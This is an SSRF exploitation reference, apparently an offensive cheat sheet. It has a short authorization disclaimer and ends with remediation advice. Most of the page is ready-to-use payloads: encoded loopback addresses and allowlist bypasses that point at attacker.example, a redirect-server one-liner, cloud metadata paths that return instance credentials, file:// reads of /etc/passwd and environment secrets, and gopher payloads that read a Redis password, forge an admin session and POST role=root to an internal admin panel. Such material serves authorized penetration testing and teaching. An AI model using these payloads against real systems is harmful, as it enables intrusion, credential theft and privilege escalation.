---
title: Server-side request forgery — Reference
brand: SS<span>RF</span>
tagline: SSRF reference · by filter
sub: The server fetches what you ask for. Find out what it refuses, then ask differently
---
A practical reference for finding and exploiting **server-side request forgery**: making a server
send requests of your choosing, from its own place on the network. Use only on systems you are
authorized to test. `ATTACKER` is a server you control.

# Workflow

```
1. Find every feature that takes an address: previews, imports, webhooks, avatars, feeds, PDF
   export, "upload from URL", integrations. Also addresses hidden in XML, SVG, JSON and headers.
2. Point it at your own server. Who connects? From which IP, with which User-Agent and headers?
3. Do you see the answer (full SSRF), an error that depends on it (semi-blind), or nothing (blind)?
4. Ask for the server itself: http://127.0.0.1/ and the ports you expect. Then the internal network.
5. If it refuses, find the rule: which string, which check, at which moment? Then bypass that rule.
```

# What to aim at {#targets}

| Target | Address | What you get |
|---|---|---|
| The server itself | `http://127.0.0.1:PORT/`, `http://localhost/` | Admin panels and tools that trust loopback |
| Internal network | `http://10.x`, `http://172.16-31.x`, `http://192.168.x` | Wikis, dashboards, CI, databases with web UIs |
| Cloud metadata | `http://169.254.169.254/` | Instance credentials (see below) |
| Local files | `file:///etc/passwd` | Source code, keys, configuration |
| Services without HTTP | `dict://`, `gopher://` to Redis, memcached, SMTP | Their data, sometimes code execution |
| Your own server | `http://ATTACKER/` | Proof, the server's outgoing headers and tokens |

# Reaching it

## The basic case {#basic}

```
http://127.0.0.1/                     http://localhost:8080/admin
http://127.0.0.1:22/                  an error that differs between open and closed ports is a port scanner
```

Look for a map before guessing: health and status pages, error messages, `robots.txt`,
JavaScript files and documentation often name internal hosts and ports.

## Other schemes {#schemes}

The library behind the feature usually speaks more than HTTP.

```
file:///etc/passwd                     file:///proc/self/environ          file:///var/www/html/config.php
file:///proc/self/cmdline              file:///etc/hosts                  (what else is on this network?)
dict://127.0.0.1:6379/INFO             ftp://ATTACKER/x                   gopher://127.0.0.1:6379/_...
php://filter/convert.base64-encode/resource=index.php                    (PHP stream wrappers, when the code uses fopen)
```

# Getting past filters

## A denylist of names {#denylist}

If the check looks at how the address is written, write it another way. All of these are 127.0.0.1:

```
http://127.1/                http://127.0.1/               http://0/                 (short forms)
http://2130706433/           (decimal)                     http://0x7f000001/        (hexadecimal)
http://0177.0.0.1/           (octal)                       http://0x7f.0.0.1/        (mixed)
http://[::1]/                http://[::ffff:127.0.0.1]/    http://[0:0:0:0:0:ffff:7f00:1]/
http://127.0.0.1.nip.io/     http://localtest.me/          (public names that resolve to loopback)
http://LOCALHOST/            http://localhost./            (case, trailing dot)
```

169.254.169.254 is also `2852039166`, `0xa9fea9fe` and `[::ffff:a9fe:a9fe]`.

## An allowlist of hosts {#allowlist}

Find out how the allowed host is compared, then build an address that satisfies the comparison
and goes elsewhere.

```
# "starts with http://allowed.example"
http://allowed.example@127.0.0.1/                 userinfo: the real host comes after the @
http://allowed.example.attacker.example/          a longer name
# "contains allowed.example"
http://127.0.0.1/?allowed.example                 http://127.0.0.1/#allowed.example
http://attacker.example/allowed.example
# "ends with allowed.example"
http://attacker-allowed.example/                  http://127.0.0.1/x.allowed.example
# the parser that checks and the library that fetches disagree
http://127.0.0.1\@allowed.example/                http://allowed.example%2523@127.0.0.1/
http://127.0.0.1#@allowed.example/                http://allowed.example:80@127.0.0.1:8080/
```

## Redirects {#redirects}

A check that resolves the name and inspects the address is hard to fool, once. If the fetcher
then follows redirects, the second request is never checked.

```
# on your server: any page that answers
HTTP/1.1 302 Found
Location: http://127.0.0.1:8158/

# one-liners for that
python3 -c "import http.server as h;h.HTTPServer(('',8000),type('R',(h.BaseHTTPRequestHandler,),{'do_GET':lambda s:(s.send_response(302),s.send_header('Location','http://127.0.0.1/'),s.end_headers())})).serve_forever()"
```

Try 301, 302, 303, 307 and 308: some clients only follow some of them. A redirect can also
change the scheme (`gopher://`, `file://`) when the client allows it.

## An open redirect on the allowed host {#open-redirect}

When only one exact host is allowed, look for something **on that host** that redirects:
click trackers, login `?next=`, language switchers, `/out?url=`.

```
http://allowed.example/out?to=http://127.0.0.1:8159/
# an address inside an address: encode the inner one
http://allowed.example/out?to=http%3A%2F%2F127.0.0.1%3A8159%2Fv1%2Fbackup%3Ftoken%3Dabc
```

## DNS tricks

```
# A name of yours that resolves to an internal address passes "is it a valid public-looking name?"
internal.attacker.example  A  127.0.0.1

# DNS rebinding: the name answers with a public address for the check and an internal one for the fetch
# (two lookups, very short TTL). Tools: rbndr.us, singularity.
```

# Blind SSRF {#blind}

Nothing comes back. The request still happens.

```
1. Send it to your own server and read what arrives: source IP, User-Agent, and above all headers.
   Outgoing requests often carry secrets: Authorization, API keys, signatures, cookies.
2. Tell open from closed by time or by error text: a closed port fails at once, a filtered one hangs.
3. Aim at services where the request itself does something: an unauthenticated internal API,
   Redis through gopher, a webhook that triggers a job.
```

# Cloud metadata {#cloud-metadata}

Every big cloud gives its instances a metadata service at a link-local address. It is not in the
private ranges that filters usually block.

```
# AWS (IMDSv1: plain GET)
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/            -> the role name
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE         -> AccessKeyId, SecretAccessKey, Token
http://169.254.169.254/latest/user-data                                       -> start-up scripts, often with secrets

# Google Cloud (needs the header Metadata-Flavor: Google)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# Azure (needs the header Metadata: true)
http://169.254.169.254/metadata/instance?api-version=2021-02-01
# DigitalOcean                    http://169.254.169.254/metadata/v1/
# Alibaba                         http://100.100.100.200/latest/meta-data/
```

> IMDSv2 on AWS wants a token obtained with a PUT request and a custom header, which a plain
> SSRF cannot send. Where version 1 is still enabled, none of that applies.

# Other protocols {#other-protocols}

`dict://` and `gopher://` let an HTTP-only bug talk to services that read plain text.

```
# dict: sends one line. Handy for a first look.
dict://127.0.0.1:6379/INFO
dict://127.0.0.1:6379/KEYS%20*
# ...but curl turns every colon of that line into a space: useless for a key like app:mail:password

# gopher: sends exactly the bytes after the first character of the path. %0D%0A is a line break.
gopher://127.0.0.1:6379/_GET%20app%3Amail%3Apassword%0D%0AQUIT%0D%0A
gopher://127.0.0.1:6379/_SET%20session%3Aabc%20admin%0D%0AQUIT%0D%0A

# gopher can also write a whole HTTP request, with any method, headers and body
gopher://127.0.0.1:8080/_POST%20/admin/users%20HTTP/1.1%0D%0AHost:%20x%0D%0AContent-Length:%209%0D%0A%0D%0Arole=root
```

End a Redis conversation with `QUIT`, or the connection stays open until it times out. Tools
such as Gopherus build these payloads for Redis, MySQL, FastCGI and SMTP.

# Remediation

- Decide what the feature needs to reach and allow only that: a list of hosts, or a fetching
  proxy on a network segment that cannot see anything internal.
- Allow `http` and `https` only. Disable every other scheme in the client.
- Resolve the name, check the resulting address against loopback, private and link-local ranges,
  and connect to **that** address. Check again after every redirect, or do not follow redirects.
- Do not send internal credentials on requests to addresses that users supply.
- Internal services need authentication of their own: "only reachable from inside" stops being
  true the day one inside machine fetches addresses for outsiders.
- In the cloud, require IMDSv2 and give instance roles the least they need.
